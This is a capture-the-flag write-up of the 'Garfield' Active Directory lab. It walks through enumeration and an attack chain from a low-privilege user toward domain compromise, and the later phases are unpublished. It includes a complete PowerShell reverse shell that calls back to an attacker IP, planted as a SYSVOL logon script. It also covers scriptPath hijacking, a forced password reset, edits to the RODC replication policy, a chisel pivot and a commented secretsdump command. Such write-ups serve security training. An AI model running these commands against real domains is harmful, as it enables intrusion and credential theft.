
# Garfield - Writeup


| | |
| :--- | :--- |
| **Targets** | `DC01.garfield.htb` (`10.129.114.124`) `RODC01.garfield.htb` (`192.168.100.2`)|
| **Target Environment** | Microsoft Windows Server - Active Directory Domain Services (AD DS) |
| **Assessment Type** |  Internal Active Directory Infrastructure Penetration Test |
| **Difficulty** | `Hard` |
| **Operator / Author** | **ANXS3C** |


> **Disclaimer & Terms of Use**
> 
> This writeup is published strictly for **educational purposes, authorized security research, and defensive awareness**. All techniques, commands, and exploitation steps documented herein were performed exclusively within a controlled, authorized virtual lab environment.
> 
> **Do not** attempt to apply these methods against any system, network, or infrastructure without explicit, prior written authorization from the system owner. Unauthorized access to computer systems is illegal. The author (**ANXS3C**) assumes no responsibility or liability for any misuse, damage, or legal consequences resulting from the information provided in this repository.

<img src='./imgs/GARFIELD.png'>

## Machine info

As is common in real life pentests, you will start the Garfield box with credentials for the following account `j.arbuckle` / `Th1sD4mnC4t!@1978`

## About
Garfield is a hard-difficulty Windows Active Directory machine that focuses on `ACL abuse` and `RODC misconfigurations`. Starting from a low-privileged domain user, we identify **writable attributes** through manual **ACL enumeration** and exploit the `scriptPath property` to gain **code execution**, **The attack chain** progresses through **password reset abuse**, followed by **RODC attribute manipulation**, ultimately leading to extraction of privileged credentials and **full domain compromise**

## Engagement Overview

This assessment examined the security posture of the `GARFIELD.HTB` Active Directory environment, focusing on weaknesses in identity and access management, domain object permissions, and Read-Only Domain Controller (RODC) configuration.

The assessment followed an enumeration-driven approach to identify exploitable attack paths, assess privilege boundaries, and evaluate the security implications of misconfigurations across the domain infrastructure

<br>

## Reconnaissance
**Discover open ports**

I started by performing a full TCP port scan against the target

```bash
nmap -Pn -vv --min-rate 5000 -p- --open $target -oN open-ports
```

```bash
.
..
Discovered open port 135/tcp on 10.129.114.124
Discovered open port 3389/tcp on 10.129.114.124
Discovered open port 139/tcp on 10.129.114.124
Discovered open port 53/tcp on 10.129.114.124
Discovered open port 464/tcp on 10.129.114.124
Discovered open port 445/tcp on 10.129.114.124
Discovered open port 3268/tcp on 10.129.114.124
Discovered open port 389/tcp on 10.129.114.124
Discovered open port 593/tcp on 10.129.114.124
Discovered open port 636/tcp on 10.129.114.124
Discovered open port 88/tcp on 10.129.114.124
..
.
```

I extracted their port numbers and stored them in a comma-separated variable
```bash
ports=$(cat open-ports | tail -n +2 | awk -F '/' '{print $1}' | tr '\n' ',' | sed 's/,,$//')
```

<img src='./imgs/extracted-ports-enum.png'>

<br>

**identify services, versions and informations**

I performed a targeted scan to enumerate the exposed services, determine their versions, and retrieve information
```bash
nmap -Pn -vv -sC -sV --min-rate 5000 --max-retries 3 -p $ports $target -oN serv-vers-infos.txt
```
```bash
Target_Name: GARFIELD
NetBIOS_Domain_Name: GARFIELD
NetBIOS_Computer_Name: DC01
DNS_Domain_Name: garfield.htb
DNS_Computer_Name: DC01.garfield.htb
DNS_Tree_Name: garfield.htb
Product_Version: 10.0.17763
System_Time: 2026-11-01T08:45:28+00:00
Service Info: Host: DC01; OS: Windows;
Microsoft Windows Kerberos (server time: 2026-11-25 20:34:30Z)

```
---

### Configuring Domain Name Resolution

After identifying the target as an Active Directory Domain Controller, I added its **hostname** and fully qualified domain name (**FQDN**) to my local **/etc/hosts** file, This allowed me to resolve the domain and DC hostname locally without relying on external DNS resolution

```bash
sudo echo "$target garfield.htb DC01.garfield.htb" | sudo tee -a /etc/hosts
```
<br>

### Identifying and Correcting Kerberos Clock Skew

Before proceeding with Kerberos enumeration, I checked the time synchronization **between** my attacking machine and the Domain Controller

`Kerberos` relies on `time synchronization` between the `client` and the `Domain Controller` to validate `authentication timestamps` and prevent `replay attacks`, by default, active directory allows a maximum clock difference of 5 minutes. If this threshold is exceeded, `Kerberos authentication` may fail even when valid credentials are provided, resulting in errors such as `KRB_AP_ERR_SKEW`

During service enumeration, I identified the Domain Controller's system time:

```bash
timedatectl
ntpdate -q $target 
```
my local machine reported : 03:12:47 <br>
targeted machine reported : 08:45:28 

**calculating the clock skew** :<br> 
`clock skew` = (08:45:28 - 03:12:47) = 05:32:41 

Domain Controller: 08:45:28<br>
Attacking Machine: 03:12:47<br>
Clock Skew:        05:32:41<br>

This indicated a clock difference of 5 hours, 32 minutes, and 41 seconds, significantly exceeding the default **Kerberos tolerance** of 5 minutes. 
Therefore, I needed to synchronize my attacking machine's clock with the Domain Controller before performing Kerberos-based enumeration and authentication

I disabled the local `NTP` synchronization service:
```bash
sudo timedatectl set-ntp false
```

I then synchronized my local system clock with the **NTP server** running on the target **Domain Controller** to prevent **Kerberos clock skew** issues:
```bash
sudo ntpdate -u $target
```
<br>

---

## SMB Enumeration

### Checking SMB Connectivity and Authentication

After synchronizing my system clock with the Domain Controller, I moved to SMB enumeration to identify **accessible shares**, validate the discovered **credentials**, and inspect potential **access** control weaknesses.

I first checked whether the SMB service was reachable on TCP port 445:

```bash
nc -vz $target 445
```

I verified the provided credentials

```bash
nxc smb $target -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978'
```
<img src='./imgs/smb-enum1.png'>

## Enumerating SMB Shares

After validating the credentials, I enumerated the available SMB shares using smbclient:

```bash
smbclient -L //$target/ -U 'j.arbuckle'
```
<img src='./imgs/smb-enum2.png'>

I also used smbmap to inspect share permissions and identify which resources were accessible to the authenticated user

```bash
smbmap -H $target -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978'
```
<img src='./imgs/smb-enum3-1.png'>
<img src='./imgs/smb-enum3-2.png'>

Since `SYSVOL` is a standard Active Directory share used to distribute domain-related policies and `scripts`, I investigated its **contents** and **permissions**.

<br>

### Investigating Directory and File ACLs / SYSVOL Share Permissions

I used **smbcacls** to enumerate the Access Control Lists (ACLs) associated with the domain's scripts directory.
```bash
smbcacls //$target/SYSVOL 'garfield.htb/scripts' -U 'j.arbuckle'
```
<img src='./imgs/smb-enum-acls1.png'>

`ACL:GARFIELD\IT Support:ALLOWED/OI|CI/RWXD`

OI (Object Inherit): permissions can be inherited by files<br>
CI (Container Inherit): permissions can be inherited by subdirectories<br>
RWXD: represents read, write, execute, and delete permissions<br>

This entry indicated that the `IT Support group` had an **allowed access control entry on the scripts directory**

This finding was particularly interesting because `write permissions on SYSVOL scripts` could potentially provide **an opportunity to modify domain-distributed scripts**, depending on the effective permissions and how those scripts are executed

I therefore continued investigating the script's contents and the effective permissions on the individual file to determine whether this access could be leveraged as an attack vector

<br>

I verified the membership group via ldap

```bash
ldapsearch -x -LLL -H ldap://garfield.htb -D 'j.arbuckle@garfield.htb' -W -b 'DC=garfield,DC=htb' '(sAMAccountName=j.arbuckle)' sAMAccountName MemberOf
```

<img src='./imgs/ldap-enum2-1.png'>

`j.arbuckle` > `memberOf: CN=IT Support,CN=Users,DC=garfield,DC=htb`

(as a result of ldap enumeration, the current user `j.arbuckle` **is a member of IT support' group**)

<br>

I then connected directly to the SYSVOL share to inspect its contents:

```bash
smbclient //$target/SYSVOL -U 'j.arbuckle'
```
<img src='./imgs/smb-enum4.png'>

After locating `printerDetect.bat`, I downloaded it for offline inspection:

```bash
get scripts\printerDetect.bat /tmp/printerDetect.bat
```
<img src='./imgs/smb-enum4-1.png'>

<br>

I identified the downloaded file type and reviewed its contents:

```bash
file printerDetect.bat 
cat -n printerDetect.bat
```

<img src='./imgs/smb-enum-file1.png'>
<img src='./imgs/smb-enum-file1-1.png'>

<br>

---

## LDAP Enumeration

### Identifying LDAP Exposure and Authentication

I checked whether the ldap service was accessible on port 389:
```bash
nc -vz $target 389
```

I then verified the authentication access using the provided credentials:

```bash
nxc ldap $target -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978'
```
<img src='./imgs/ldap-auth-nxc.png'>

### Discovering the Domain Naming Context

Before querying individual objects, I identified the ldap naming contexts to determine the directory's Base DN

```bash
ldapsearch -x -LLL  -H ldap://$target -b "" -s base "namingContexts"
```

### Enumerating Domain Users

I queried Active Directory for objects matching the person category and user object class

```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W  -b "DC=garfield,DC=htb" "(&(ObjectCategory=person)(ObjectClass=user))"
```

To extract only the usernames, I requested the sAMAccountName attribute:
```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W  -b "DC=garfield,DC=htb" "(&(ObjectCategory=person)(ObjectClass=user))" sAMAccountName | grep -i samaccountname
```
<img src='./imgs/ldap-enum-users.png'>

I saved the discovered usernames into a file for subsequent enumeration:
```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W  -b "DC=garfield,DC=htb" "(&(ObjectCategory=person)(ObjectClass=user))" sAMAccountName | grep -i samaccountname | tail -n +1 | awk -F ':' '{print $2}'  > users.txt
```
<img src='./imgs/ldap-enum-users-2.png'>
<img src='./imgs/ldap-enum-extracted-users.png'>

<br>

I also queried the individual account to inspect its directory attributes:

```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W  -b "DC=garfield,DC=htb" "(&(ObjectCategory=person)(ObjectClass=user)(samaccountname=j.arbuckle))" 
```
<img src='./imgs/ldap-enum-user1-attributes.png'>

### Enumerating Group Memberships

During SMB enumeration, I identified that j.arbuckle belonged to the IT Support group.

I verified this relationship directly through LDAP:

```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W -b "DC=garfield,DC=htb" '(&(objectCategory=person)(objectClass=user)(sAMAccountName=j.arbuckle))' memberOf
```
The query returned:
`memberOf: CN=IT Support,CN=Users,DC=garfield,DC=htb`

This confirmed that j.arbuckle was a member of IT Support, establishing a relationship between the authenticated account and the group previously identified in the SYSVOL ACL

I then retrieved the full attributes of the IT Support group to investigate its configuration and membership:
```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W -b 'DC=garfield,DC=htb' '(&(objectClass=group)(cn=IT Support))' '*' '+'
```

### Enumerating Domain Computers

I enumerated computer objects to identify domain-joined systems and understand the infrastructure exposed through Active Directory
```bash
ldapsearch -x -LLL  -H ldap://$target -D 'j.arbuckle@garfield.htb' -W -b 'DC=garfield,DC=htb' '(objectClass=computer)' sAMAccountName
```
<img src='./imgs/ldap-enum-domain-controllers.png'>

<br>

I continued my enumeration using bloodhound

---

<br>

## Bloodhound Enumeration

After completing SMB, RPC, and LDAP enumeration, I moved to bloodhound to map the Active Directory environment and identify relationships between users, groups, computers, and domain objects

My objective was to analyze the domain's attack paths, identify privilege relationships, and discover potentially exploitable permissions that were not immediately obvious through traditional enumeration

### Collecting Active Directory Data


```bash
bloodhound-python -ns 10.129.114.124 -d garfield.htb -dc DC01.garfield.htb -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' -c All
```
<img src='./imgs/bloodhound-enum1.png'>

After collection, I compressed the generated JSON files into an archive for importing into BloodHound:
```bash
zip -j bloodhound-json-res.zip bloodhound-json-res/*.json 
```

### BloodHound

I started the Neo4j database service, which BloodHound uses as its graph database backend, and launched the bloodhound interface
```bash
sudo neo4j start
bloodhound
```

<img src='./imgs/bloodhound-enum-domain-users.png'>
<img src='./imgs/bloodhound-enum-l-wilson-priv-on-l-wilson-adm.png'>
<img src='./imgs/bloodhound-enum-l-wilson-adm-priv-on-rdodc01.png'>
<img src='./imgs/bloodhound-enum-l-wilson-adm-priv-on-rdodc01-1.png'>


## Enumerating Writable Active Directory Objects

In addition to graph analysis, I used bloodyAD to identify Active Directory objects and attributes that the authenticated user could potentially modify

I restricted the query to user objects using --otype USER and enabled detailed output to inspect the writable attributes and associated permissions

```bash
bloodyAD -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' -d garfield.htb --host $target get writable --otype USER --detail
```

<img src='./imgs/bloodyad-enum-writeable1.png'>
<img src='./imgs/bloodyad-enum-writeable1-1.png'>
<img src='./imgs/bloodyad-enum-writeable1-3.png'>


## Enumeration Results :

The results revealed that `j.arbuckle had write permissions on the scriptPath attribute` of several user objects, including Guest, krbtgt_8245, Liz Wilson, and Liz Wilson ADM

This identified additional potential `ACL misconfigurations` that could be investigated for **privilege escalation** or **lateral movement**

During ACL enumeration, I identified two ACL abuse opportunities:

`ACL abuse 1` (SMB Share / File System ACL) (smbcacls)

I discovered that the **GARFIELD\IT Support group** had **RWXD permissions** on the **scripts directory** within the **SYSVOL share**. These permissions provided read, write, execute, and delete access, making the directory worth investigating for potential logon script abuse

`ACL abuse 2` (Active Directory Object ACL) (bloodyad)

I identified that **j.arbuckle had WriteProperty permissions over the scriptPath attribute** of multiple user objects, including Liz Wilson ADM

since scriptPath is associated with user logon scripts, this represented a potential opportunity to investigate `logon script abuse`, particularly against the Liz Wilson ADM account

These two misconfigurations presented a clear attack path: uploading a malicious payload to the writable `SYSVOL\scripts` directory and modifying the `scriptPath` attribute of a privileged user like Liz Wilson ADM to execute it upon logon

<br>

---

## Exploiting Logon Script Abuse (Privilege Escalation)

To chain the two identified ACL misconfigurations, I created a malicious batch logon script (`printerDetect.bat`) containing a Base64-encoded PowerShell reverse shell and configured the target user's `scriptPath` attribute to execute it upon logon

### Weaponization

To exploit the writable `SYSVOL` share, I generated a PowerShell reverse shell payload and encoded it in **UTF-16LE Base64** to prevent character escaping issues inside a batch script:


```bash
PSCMD='$client = New-Object System.Net.Sockets.TCPClient("10.10.14.158",9292);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()'
```
```bash
ENC_PSCMD=$(echo -n $PSCMD | iconv -t UTF-16LE | base64 -w 0)
```

Next, I embedded the encoded command inside `printerDetect.bat` so it executes silently when triggered:

```bash
cat << EEE > printerDetect.bat
@echo off
powershell -nop -noni -w hidden -ep bypass -enc $ENC_PSCMD 
EEE
```

<img src='./imgs/weaponization.png'>

### Delivery

I connected to the `SYSVOL` share, removed the original and put new script

```bash
smbclient //garfield.htb/SYSVOL -U 'j.arbuckle%Th1sD4mnC4t!@1978' -c 'recurse ON; prompt OFF; cd garfield.htb/scripts; del printerDetect.bat'

smbclient //garfield.htb/SYSVOL -U 'j.arbuckle%Th1sD4mnC4t!@1978' -c 'recurse ON; prompt OFF; cd garfield.htb/scripts; put printerDetect.bat'
```

<img src='./imgs/del-old-put-new.png'>

### Hijacking the Target User's scriptPath Attribute

<!--
before set scripthPath for l.wilson:

<img src='./imgs/before-set-scriptPath-object-on-lizwilson.png'>

<br>
-->


I abused `j.arbuckle`'s `WriteProperty` permissions to update `scriptPath` attribute of **l.wilson**, so that it pointed to the newly uploaded `printerDetect.bat` file:

```bash
bloodyAD -d garfield.htb --host $target -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' set object 'CN=Liz Wilson,CN=Users,DC=garfield,DC=htb' scriptPath -v printerDetect.bat
```
<img src='./imgs/set-scriptpath-to-target-user.png'>

<br>

scriptPath for l.wilson was added :

<img src='./imgs/after-set-scriptPath-object-on-lizwilson.png.png'>

## Lateral Movement to (l.wilson)

After setting up listener on port 9292 and waiting for the target user's logon event to trigger the script

As result I received a reverse shell connection as `GARFIELD\l.wilson`, successfully achieving lateral movement:

<img src='./imgs/lateralmovement1.png'>

<br><br>

---

## Privilege Escalation (`l.wilson` to `l.wilson_adm`)

### BloodHound Analysis: 

After compromising l.wilson, I reviewed her outbound object control permissions and discovered that `l.wilson` has the **`ForceChangePassword`** privilege over the administrative account `l.wilson_adm`.

<img src='./imgs/bloodhound-enum-l-wilson-priv-on-l-wilson-adm.png'>
<br>

This privilege allows me as l.wilson to reset the password of target user without knowing their current password

### Resetting `l.wilson_adm`'s Password

From l.wilson session, I reset password of l.wilson_adm:

```powershell
$npassw = ConvertTo-SecureString 'RedTeam@2026' -AsPlainText -Force
Set-ADAccountPassword -Identity l.wilson_adm -NewPassword $npassw -Reset
```

<img src='./imgs/reset-passw-of-lwilsonadm.png'>

## Lateral Movement to (l.wilson_adm)

```bash
evil-winrm -i $target -u 'l.wilson_adm' -p 'RedTeam@2026'
```

<img src='./imgs/lateral-movemnt2.png'>

<br>

> **Current Attack Chain Status:** `j.arbuckle` -> `l.wilson` -> `l.wilson_adm`

<br><br>

---

## Privilege Escalation (RODC)

### l.wilson_adm & RODC Enumeration

<img src='./imgs/bloodhound-enum-l-wilson-adm-addself-rodcadm-grp-1.png'>
<img src='./imgs/bloodhound-enum-l-wilson-adm-addself-rodcadm-grp.png'>

The analysis revealed that **l.wilson_adm** had the `AddSelf` permission over the `RODC Administrators` group 

This permission allowed the account to add itself as a member of the group, potentially providing administrative privileges over the RODC

<br>

### Abusing RODC Administrators Group Membership (AddSelf)

I leveraged this permission to **add** `l.wilson_adm` to the `RODC Administrator` group:

 ```bash
bloodyAD -d garfield.htb --host dc01.garfield.htb -u 'l.wilson_adm' -p 'RedTeam@2026' add groupMember "RODC Administrators" 'l.wilson_adm'
```

<img src='./imgs/addself_l_wilson_adm1.png'>

The operation succeeded, and l.wilson_adm was added to the RODC Administrators group

This provided the group membership required for the next stage of the RODC attack chain

<br>

### Enumerating the Password Replication Policy (PRP)

With membership in the RODC Administrators group, I proceeded to examine the RODC's Password Replication Policy (PRP)

The `msDS-RevealOnDemandGroup` attribute specifies which security principals are permitted to have their credentials replicated and cached on the RODC

<br>I first inspected this attribute on the RODC01$ computer account:

```bash
bloodyAD -d garfield.htb --host dc01.garfield.htb -u 'l.wilson_adm' -p 'RedTeam@2026' get object 'RODC01$' --attr msDS-RevealOnDemandGroup
```

<img src='./imgs/get-check-revalondemandgroup.png'>

The output showed that the allowed list contained only the Allowed RODC Password Replication Group

<br>I also examined the `msDS-NeverRevealGroup` attribute to identify accounts explicitly excluded from password replication

```bash
bloodyAD -d garfield.htb --host dc01.garfield.htb -u 'l.wilson_adm' -p 'RedTeam@2026' get object 'RODC01$' --attr msDS-NeverRevealGroup
```

<img src='./imgs/get-check-neverrevalgroup.png'>

<br>

### Modifying RODC Configuration and Password Replication Policy (PRP)

<br>After identifying the existing **PRP configuration**, I modified the msDS-RevealOnDemandGroup attribute to include the `Domain Admins` group alongside the existing allowed group:

```bash
bloodyAD -d garfield.htb --host dc01.garfield.htb -u 'l.wilson_adm' -p 'RedTeam@2026' set object 'RODC01$' msDS-RevealOnDemandGroup -v 'CN=Allowed RODC Password Replication Group,CN=Users,DC=garfield,DC=htb' -v 'CN=Domain Admins,CN=Users,DC=garfield,DC=htb'
```
<img src='./imgs/update-revalondemandgroup-add-domainusersgrp.png'>

<br>To verify the modification, I queried the attribute again:

```bash
bloodyAD -d garfield.htb --host dc01.garfield.htb -u 'l.wilson_adm' -p 'RedTeam@2026' get object 'RODC01$' --attr msDS-RevealOnDemandGroup
```

<img src='./imgs/get-check-neverrevalgroup2.png'>

The update was successful, allowing `Domain Admin accounts` to be eligible for **password replication** to the **RODC**

<br>I then modified the `managedBy` attribute of the `RODC01$` computer object, setting it to `l.wilson_adm`

```bash
bloodyAD -d garfield.htb --host dc01.garfield.htb -u 'l.wilson_adm' -p 'RedTeam@2026' set object 'RODC01$' managedBy -v "CN=Liz Wilson ADM,CN=Users,DC=garfield,DC=htb"
```

<img src='./imgs/modify-managedby-attr-setto_lwilsonadm.png'><br>

<br>To verify the modification, I queried the attribute again:

```bash
bloodyAD -d garfield.htb --host dc01.garfield.htb -u 'l.wilson_adm' -p 'RedTeam@2026' get object 'RODC01$' --attr managedBy
```

<img src='./imgs/get-check-managedby-attrb.png'>

The output confirmed that **RODC01$** was now managed by **l.wilson_adm**

<br>

### Identifying the Internal RODC

To understand the network layout, I first inspected the network configuration of `DC01` from my winrm session:

```powershell
*Evil-WinRM* PS C:\Users\l.wilson_adm> ipconfig
```

<img src='./imgs/netconf-enum.png'>

The output revealed that `DC01` had two network interfaces:

- `vEthernet (Switch01)`: `192.168.100.1/24`, connected to an internal network
- `Ethernet0 3`: `10.129.114.124/16`, connected to the htb network

<br>

I then queried DNS to identify the IP address of the RODC:

```powershell
*Evil-WinRM* PS C:\Users\l.wilson_adm> nslookup RODC01.garfield.htb
```

<img src='./imgs/netconf-enum-internalnet.png'>

The hostname resolved to `192.168.100.2`, placing `RODC01` on the same internal subnet as `DC01` (`192.168.100.0/24`).

<br>I then verified connectivity between the two hosts:

```powershell
*Evil-WinRM* PS C:\Users\l.wilson_adm> ping 192.168.100.2
```

<img src='./imgs/net-conf-enum-ping-btw-dcs.png'>

The successful response confirmed that `DC01` could communicate with `RODC01`

However, my attacking machine had no direct route to this internal subnet, making network pivoting through `DC01` necessary

<br>

## Pivoting - Establishing a SOCKS Tunnel to the internal network

I used chisel to establish a reverse socks tunnel, allowing me to route traffic from my attacking machine through the compromised domain controller and access hosts on the internal network

Before establishing the SOCKS tunnel, I transferred the chisel binary to `DC01` through the existing winrm session running as `l.wilson_adm`:

```powershell
*Evil-WinRM* PS C:\Users\l.wilson_adm> upload chisel.exe
```

on my attacking machine, I started the chisel server on port 7272 with reverse tunneling enabled:

```bash
./chisel server -p 7272 --reverse
```

<img src='./imgs/startchisel1.png'>

<br>Then, from the winrm session on **DC01** as **l.wilson_adm**, I connected the **chisel client** back to my **attacking machine** and requested a **reverse SOCKS proxy**:

```bash
.\chisel.exe client 10.10.14.158:7272 R:socks
```

<img src='./imgs/chisel-connected.png'>

The client successfully connected to the server, and the server confirmed that the reverse SOCKS proxy was listening on 127.0.0.1:1080. This established a pivot through DC01, allowing me to route traffic from my attacking machine to the internal network (RODC)

<br><br>

<!-- 
To verify that the SOCKS tunnel provided access to the internal network, I tested connectivity to the SMB service on `RODC01` through proxychains:

```bash
proxychains -q nc -zv -w 5 192.168.100.2 445
proxychains -q nmap -vv -Pn -sT -p- --open 192.168.100.2
proxychains -q nmap -vv -Pn -sT --top-ports 500 --open 192.168.100.2
```

<img src='[def]'>

The connection succeeded, confirming that I could reach `RODC01` over TCP port `445` through the established Chisel tunnel

### Dumping Credentials from the RODC
With connectivity to the RODC confirmed, I used Impacket's secretsdump.py to extract the locally stored account credentials and Kerberos keys

```bash
proxychains -q impacket-secretsdump 'garfield.htb/l.wilson_adm:<PASSWORD>@192.168.100.2' -use-vss
```

The command successfully connected to RODC01 through the SOCKS proxy and retrieved the available password hashes and Kerberos keys

### Enumerating RODC-Specific Kerberos Configuration
### Forging an RODC-Specific Golden Ticket
### Exploiting the Kerberos Key List Request
### Administrator Access

-->

I will publish the remaining phases of this write-up next week

<br>

> Dumping Credentials from the RODC

> Enumerating RODC-Specific Kerberos Configuration

> Forging an RODC-Specific Golden Ticket

> Exploiting the Kerberos Key List Request

> Administrator Access